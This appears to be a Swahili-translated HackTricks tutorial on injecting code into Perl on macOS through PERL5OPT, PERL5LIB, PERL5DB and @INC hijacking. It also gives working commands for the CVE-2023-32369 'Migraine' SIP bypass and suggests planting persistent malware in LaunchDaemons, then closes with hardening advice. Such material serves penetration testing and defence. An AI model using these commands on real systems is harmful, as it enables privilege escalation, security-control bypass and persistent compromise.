# <span class="translation-source-anchor" id="macos-perl-applications-injection"></span>Uingizaji wa programu za Perl kwenye macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="via-perl5opt--perl5lib-env-variable"></span>Kupitia vigezo vya mazingira `PERL5OPT` na `PERL5LIB`

Kwa kutumia kigezo cha mazingira **`PERL5OPT`** , inawezekana kuifanya **Perl** itekeleze amri zozote programu ya mkalimani inapoanza (hata **kabla** mstari wa kwanza wa hati lengwa haujachanganuliwa).  
Kwa mfano, unda hati hii:

```perl:test.pl
#!/usr/bin/perl
print "Hello from the Perl script!\n";
```

Sasa **hamisha kigezo cha mazingira** na utekeleze hati ya **perl** :

```bash
export PERL5OPT='-Mwarnings;system("whoami")'
perl test.pl # This will execute "whoami"
```

Chaguo jingine ni kuunda moduli ya Perl (kwa mfano `/tmp/pmod.pm`):

```perl:/tmp/pmod.pm
#!/usr/bin/perl
package pmod;
system('whoami');
1; # Modules must return a true value
```

Kisha tumia vigezo vya mazingira ili moduli ipatikane na kupakiwa kiotomatiki:

```bash
PERL5LIB=/tmp/ PERL5OPT=-Mpmod perl victim.pl
```

### <span class="translation-source-anchor" id="other-interesting-environment-variables"></span>Vigezo vingine vya mazingira vinavyovutia

- **`PERL5DB`** – mkalimani anapoanzishwa kwa kutumia alama ya **`-d`** (kitatuzi), maudhui ya `PERL5DB` hutekelezwa kama msimbo wa Perl *ndani* ya muktadha wa kitatuzi.  
  Ukiweza kuathiri mazingira **na** alama za mstari wa amri za mchakato wa Perl wenye mapendeleo, unaweza kufanya jambo kama hili:
  
  ```bash
  export PERL5DB='system("/bin/zsh")'
  sudo perl -d /usr/bin/some_admin_script.pl   # will drop a shell before executing the script
  ```

- **`PERL5SHELL`** – kwenye Windows kigezo hiki hudhibiti programu ya ganda ambayo Perl itatumia inapohitaji kuanzisha ganda. Kimetajwa hapa kwa ukamilifu tu, kwa kuwa hakihusiki kwenye macOS.

Ingawa `PERL5DB` inahitaji swichi ya `-d`, ni kawaida kukuta hati za matengenezo au usakinishaji zinazoendeshwa kama *root* zikiwa na alama hii imewashwa kwa utatuzi wa kina, hivyo kufanya kigezo hiki kuwa njia halali ya kupandisha mapendeleo.

## <span class="translation-source-anchor" id="via-dependencies-inc-abuse"></span>Kupitia vitegemezi (matumizi mabaya ya @INC)

Inawezekana kuorodhesha njia ya utafutaji ya Perl (**`@INC`**) kwa kuendesha:

```bash
perl -e 'print join("\n", @INC)'
```

Matokeo ya kawaida kwenye macOS 13/14 yanaonekana hivi:

```bash
/Library/Perl/5.30/darwin-thread-multi-2level
/Library/Perl/5.30
/Network/Library/Perl/5.30/darwin-thread-multi-2level
/Network/Library/Perl/5.30
/Library/Perl/Updates/5.30.3
/System/Library/Perl/5.30/darwin-thread-multi-2level
/System/Library/Perl/5.30
/System/Library/Perl/Extras/5.30/darwin-thread-multi-2level
/System/Library/Perl/Extras/5.30
```

Baadhi ya folda zilizorejeshwa hazipo kabisa; hata hivyo, **`/Library/Perl/5.30`** ipo, *hailindwi* na SIP, na iko *kabla* ya folda zinazolindwa na SIP. Kwa hiyo, ukiweza kuandika kama *root* , unaweza kuweka moduli hasidi (kwa mfano `File/Basename.pm`) ambayo *itapakiwa kwanza* na hati yoyote yenye mapendeleo inayoingiza moduli hiyo.

> [!WARNING]
> Bado unahitaji kuwa **root** ili kuandika ndani ya `/Library/Perl`, na macOS itaonyesha kidokezo cha **TCC** kinachoomba *Ufikiaji Kamili wa Diski* kwa mchakato unaotekeleza operesheni ya kuandika.

Kwa mfano, ikiwa hati inaagiza **`use File::Basename;`** , ingewezekana kuunda `/Library/Perl/5.30/File/Basename.pm` yenye msimbo unaodhibitiwa na mshambulizi.

## <span class="translation-source-anchor" id="sip-bypass-via-migration-assistant-cve-2023-32369-migraine"></span>Kukwepa SIP kupitia Msaidizi wa Uhamishaji (CVE-2023-32369 “Migraine”)

Mnamo Mei 2023, Microsoft ilifichua **CVE-2023-32369**, iliyopewa jina la utani **Migraine**, mbinu ya baada ya uvamizi inayomwezesha mshambulizi wa *root* **kukwepa kabisa Ulinzi wa Uadilifu wa Mfumo (SIP)**.  
Kijenzi kilicho hatarini ni **`systemmigrationd`**, daemon iliyopewa haki ya **`com.apple.rootless.install.heritable`**. Kila mchakato tanzu unaoanzishwa na daemon hii hurithi haki hiyo na kwa hiyo huendeshwa **nje ya** vizuizi vya SIP.<sup>[[1]](#references)</sup>

Miongoni mwa michakato tanzu iliyotambuliwa na watafiti ni mkalimani aliyesainiwa na Apple:<sup>[[1]](#references)</sup>

```
/usr/bin/perl /usr/libexec/migrateLocalKDC …
```

Kwa kuwa Perl huzingatia `PERL5OPT` (na Bash huzingatia `BASH_ENV`), kuathiri *mazingira* ya daemon kunatosha kupata utekelezaji wa amri zozote katika muktadha usio na SIP:<sup>[[1]](#references)[[2]](#references)</sup>

```bash
# As root
launchctl setenv PERL5OPT '-Mwarnings;system("/private/tmp/migraine.sh")'

# Trigger a migration (or just wait – systemmigrationd will eventually spawn perl)
open -a "Migration Assistant.app"   # or programmatically invoke /System/Library/PrivateFrameworks/SystemMigration.framework/Resources/MigrationUtility
```

Wakati `migrateLocalKDC` inapoendeshwa, `/usr/bin/perl` huanza ikiwa na `PERL5OPT` hasidi na kutekeleza `/private/tmp/migraine.sh` *kabla SIP haijawezeshwa tena*. Kutoka kwenye hati hiyo, kwa mfano, unaweza kunakili programu hasidi ndani ya **`/System/Library/LaunchDaemons`** au kuweka sifa iliyopanuliwa ya `com.apple.rootless` ili kufanya faili **isiweze kufutwa**.

Apple ilirekebisha tatizo hilo katika macOS **Ventura 13.4**, **Monterey 12.6.6** na **Big Sur 11.7.7**, lakini mifumo ya zamani au isiyosasishwa bado inaweza kushambuliwa.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="hardening-recommendations"></span>Mapendekezo ya kuimarisha usalama

1. **Futa vigeu hatari** – launchdaemon au kazi za cron zenye ruhusa za juu zinapaswa kuanza katika mazingira safi (`launchctl unsetenv PERL5OPT`, `env -i`, n.k.).
2. **Epuka kuendesha wakalimani kama root** isipokuwa inapohitajika kabisa. Tumia programu-bainari zilizokusanywa au ondoa ruhusa za juu mapema.
3. **Sanidi hati za wauzaji kwa `-T` (hali ya taint)** ili Perl ipuuze `PERL5OPT` na swichi nyingine zisizo salama wakati ukaguzi wa taint umewashwa.
4. **Endelea kusasisha macOS** – “Migraine” imerekebishwa kikamilifu katika matoleo ya sasa.

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Blogu ya Usalama ya Microsoft – Athari mpya ya macOS, Migraine, inaweza kukwepa Ulinzi wa Uadilifu wa Mfumo (CVE-2023-32369)](https://www.microsoft.com/en-us/security/blog/2023/05/30/new-macos-vulnerability-migraine-could-bypass-system-integrity-protection/)
- [2] [Hackyboiz – macOS: Sehemu ya 1 - Kukwepa SIP](https://hackyboiz.github.io/2025/05/11/clalxk/MacOS_SIP-Bypass_en/)

{{#include ../../../banners/hacktricks-training.md}}
